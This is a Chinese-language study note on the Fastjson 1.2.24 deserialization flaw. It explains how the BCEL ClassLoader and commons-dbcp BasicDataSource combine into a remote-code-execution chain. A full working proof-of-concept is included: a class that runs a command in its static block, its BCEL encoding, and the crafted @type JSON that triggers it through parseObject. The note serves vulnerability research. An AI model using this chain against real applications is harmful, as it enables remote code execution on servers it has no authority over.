---
title: "BCEL FastJason"
slug: zvwlm9hxcpubaaos
doc_id: 263172923
category: "漏洞研究"
path: "漏洞研究 / 组件 / FastJason"
created: 2026-03-27 06:44
updated: 2026-03-27 06:45
words: 5596
yuque: https://www.yuque.com/jiangyueshi-xoot8/eptvim/zvwlm9hxcpubaaos
---
# BCEL
## 
![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1771660254308-b9db8eb0-e1f5-4fab-b04e-f51bb567d04c.png)

**这个方法截取类名中BCEL后面的字段继续decode，解码后进行一系列处理返回一个JavaClass**

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1771660446080-fcb198c4-0266-4d96-b1c4-c6a4fe6840c8.png)

**JavaClass加载完成后，如果不为空，就会调用defineClass方法进行动态类加载**

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1771660645812-647b0484-b0f4-49a9-83a2-936212445bf4.png)

### 演示
**<font style="color:rgb(77, 77, 77);">示例类</font>**

```plain
package moon5.fun.sec;

import java.io.IOException;

public class Calc {
    static {
        try {
            Runtime.getRuntime().exec("calc");
        } catch (IOException e) {
            throw new RuntimeException(e);
        }
    }
}
```

**方法一**

**我们可以通过BCEL提供的**<font style="color:rgb(78, 161, 219) !important;">Repository</font><font style="color:rgb(77, 77, 77);"> 和Utility类来将Java class进行编码，</font><font style="color:rgb(78, 161, 219) !important;">Repository</font><font style="color:rgb(77, 77, 77);"> 用于将Java class转换成原生字节码，Utility用于将原生字节码转换成BCEL的字节码</font>

<font style="color:#DF2A3F;">但这种方法通常会因为环境问题导致Repository 找不到想要的类</font>

```plain
import com.sun.org.apache.bcel.internal.Repository;
import com.sun.org.apache.bcel.internal.classfile.JavaClass;
import com.sun.org.apache.bcel.internal.classfile.Utility;
import com.sun.org.apache.bcel.internal.util.ClassLoader;


public class Test {

    public static void main(String[] args) throws Exception {

        JavaClass jc = Repository.lookupClass(Calc.class.getName());
        String code = Utility.encode(jc.getBytes(),true);
        System.out.println(code);
        new ClassLoader().loadClass("$$BCEL$$" + code).newInstance();

    }

}

```

**方法二**

用 ClassParser 配合 getResourceAsStream 直接读取class文件



---

## <font style="color:rgb(51, 51, 51);">FastJason BCEL</font>
### 依赖
```plain
<dependency>
    <groupId>com.alibaba</groupId>
    <artifactId>fastjson</artifactId>
    <version>1.2.24</version>
</dependency>
<dependency>
    <groupId>commons-dbcp</groupId>
    <artifactId>commons-dbcp</artifactId>
    <version>1.4</version>
</dependency>
```

### 关键点
首先在调用**JSON.parseObject**方法时会自动调用类中的所有get方法

**处理逻辑**

在调用parseObject(String text)的时候，Fastjson会首先调用JSON.parse(text)。

如果 JSON 字符串中包含 @type，FastJson 会根据这个类名实例化对象，并调用 **Setters**（set方法）给属性赋值

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1771743148468-4b42f8c6-00a4-4b21-b964-63f46c9fd37d.png)

JSON.parseObject(String text) 方法的返回值类型是 **JSONObject，**为了满足返回值要求，FastJson 会调用 JSON.toJSON(obj) 把这个 Java Bean 转换为 JSONObject，**FastJson会通过get方法获取对象的所有属性**

---

### 利用链分析
![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1771743610407-430c49f8-2607-4ee4-b653-c68b7d325829.png)

可以看到，在<font style="color:#080808;background-color:#ffffff;">org.apache.commons.dbcp.BasicDataSource#createConnectionFactory中，我们可以通过自定义的</font>**<font style="color:#080808;background-color:#ffffff;">driverClassLoader</font>**<font style="color:#080808;background-color:#ffffff;">去加载恶意字节码</font>**<font style="color:#080808;background-color:#ffffff;">driverClassName，</font>**<font style="color:#080808;background-color:#ffffff;">并且这两个属性都有set方法，参数可控</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1771743858112-3ef0bfe6-f44e-45f4-9929-06dbc2b03267.png)

接下来查找是否有get或者set方法调用了<font style="color:#080808;background-color:#ffffff;">createConnectionFactory方法</font>

<font style="color:#080808;background-color:#ffffff;">首先createDataSource调用了createConnectionFactory方法</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1771744240695-8c9090e2-481c-4393-a58f-60d49e507a4b.png)

最后找到**<font style="color:#080808;background-color:#ffffff;">getConnection</font>**<font style="color:#080808;background-color:#ffffff;">方法调用了createConnectionFactory方法</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1771744462867-2b65e591-43b0-4032-90bb-db14765aecac.png)

---

**利用**

```plain
package moon5.fun.sec.fastJason.FastJasonBCEL;


import com.alibaba.fastjson.JSON;
import com.sun.org.apache.bcel.internal.Repository;
import com.sun.org.apache.bcel.internal.classfile.ClassParser;
import com.sun.org.apache.bcel.internal.classfile.JavaClass;
import com.sun.org.apache.bcel.internal.classfile.Utility;
import com.sun.org.apache.bcel.internal.util.ClassLoader;
import moon5.fun.sec.Calc;
import org.apache.commons.dbcp.BasicDataSource;

import java.util.LinkedHashMap;
import java.util.Map;

public class TestBCEL {

    public static void main(String[] args) throws Exception {

        //创建一个BCEL类加载器
        ClassLoader bcelClassLoader = new ClassLoader();

        //将命令执行类class文件转换成BCEL字节码
        JavaClass jc = new ClassParser(Calc.class.getResourceAsStream("Calc.class"), "Calc").parse();
        String className = "$$BCEL$$" + Utility.encode(jc.getBytes(), true);
        System.out.println(className);

        //构造恶意JSON
        Map<String, Object> dataMap = new LinkedHashMap<>();
        Map<String, Object> classLoaderMap = new LinkedHashMap<>();

        dataMap.put("@type",BasicDataSource.class.getName());
        dataMap.put("driverClassName", className);

        classLoaderMap.put("@type",bcelClassLoader.getClass().getName());
        dataMap.put("driverClassLoader",classLoaderMap);

        String json = JSON.toJSONString(dataMap);
        System.out.println(json);

        //触发RCE
        JSON.parseObject(json);



    }

}

```

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1771746264920-7911b6e7-fcd9-4252-bc69-818f683c2a9b.png)

---

**利用链总结**

首先FastJason的<font style="color:#080808;background-color:#ffffff;">parseObject方法会自动扫描所以get方法，从而触发</font>**getConnection方法**

**getConnection**方法内部最终会调用**<font style="color:#080808;background-color:#ffffff;">createConnectionFactory</font>**<font style="color:#080808;background-color:#ffffff;">方法</font>

<font style="color:#080808;background-color:#ffffff;">而</font>**<font style="color:#080808;background-color:#ffffff;">createConnectionFactory</font>**<font style="color:#080808;background-color:#ffffff;">方法中，我们可以通过可控的</font>**<font style="color:#080808;background-color:#ffffff;">dirverClassName</font>**<font style="color:#080808;background-color:#ffffff;">和</font>**<font style="color:#080808;background-color:#ffffff;">driverClassLoader</font>**<font style="color:#080808;background-color:#ffffff;">参数来动态加载我们的恶意BCEL字节码</font>

### 疑问点分析
1. **为什么driverClassLoader要用BCEL类加载器，而不是URLClassLoader或者AppClassLoader**

因为**URLClassLoader和AppClassLoader**需要文件或者网络地址，但是BCEL类加载器只需要一个经过特殊编码的字符串，就可以将其转换成字节码，从而进行加载并初始化
